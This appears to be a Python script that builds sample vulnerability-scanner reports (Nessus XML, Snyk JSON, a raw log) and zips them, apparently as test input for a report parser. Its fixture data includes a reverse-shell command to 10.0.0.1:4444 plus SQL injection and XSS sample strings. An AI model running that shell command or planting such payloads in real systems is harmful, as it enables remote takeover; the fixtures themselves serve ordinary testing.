import json
import zipfile
import os

def create_test_zip():
    # XML content
    nessus_xml = """<NessusClientData_v2>
      <Report name="Test Scan">
        <ReportHost name="192.168.1.10">
          <ReportItem pluginName="SQL Injection" severity="Critical" cvss_base_score="9.8">
            <description>The remote web server is vulnerable to SQL injection attacks.</description>
            <pluginOutput>SELECT * FROM users WHERE id = '1' OR '1'=='1'</pluginOutput>
          </ReportItem>
          <ReportItem pluginName="Remote Code Execution" severity="High" cvss_base_score="8.5">
            <description>An attacker can execute arbitrary code on the remote host.</description>
            <pluginOutput>sh -i >&amp; /dev/tcp/10.0.0.1/4444 0>&amp;1</pluginOutput>
          </ReportItem>
        </ReportHost>
      </Report>
    </NessusClientData_v2>"""

    # JSON content
    snyk_json = {
      "vulnerabilities": [
        {
          "title": "Cross-Site Scripting (XSS)",
          "severity": "high",
          "cvss_base_score": 7.5,
          "description": "The application fails to properly sanitize user-supplied input.",
          "proof": "<script>alert('XSS')</script>"
        },
        {
          "title": "Insecure Direct Object Reference (IDOR)",
          "severity": "critical",
          "cvss_base_score": 9.0,
          "description": "User can access other users' data by changing the ID in the URL.",
          "evidence": "GET /api/user/123 -> returns user 124's data"
        }
      ]
    }

    # RAW LOG content
    raw_log = """
    SCAN LOG - 2024-03-01
    [INFO] Scanning target...
    [CRITICAL] Found critical vulnerability: Buffer Overflow in legacy service. 
    CVSS Score: 9.8. 
    Impact: Full system compromise.
    
    [HIGH] Detected insecure communication protocol (Telnet) on port 23.
    """

    # Create temporary files
    with open("nessus_report.xml", "w") as f:
        f.write(nessus_xml)
    with open("snyk_report.json", "w") as f:
        json.dump(snyk_json, f, indent=2)
    with open("raw_scan.log", "w") as f:
        f.write(raw_log)

    # Create ZIP
    with zipfile.ZipFile("vulnerability_sample.zip", "w") as zf:
        zf.write("nessus_report.xml")
        zf.write("snyk_report.json")
        zf.write("raw_scan.log")

    # Cleanup temp files
    os.remove("nessus_report.xml")
    os.remove("snyk_report.json")
    os.remove("raw_scan.log")
    print("Created vulnerability_sample.zip successfully (now with XML, JSON, and RAW logs).")

if __name__ == "__main__":
    create_test_zip()
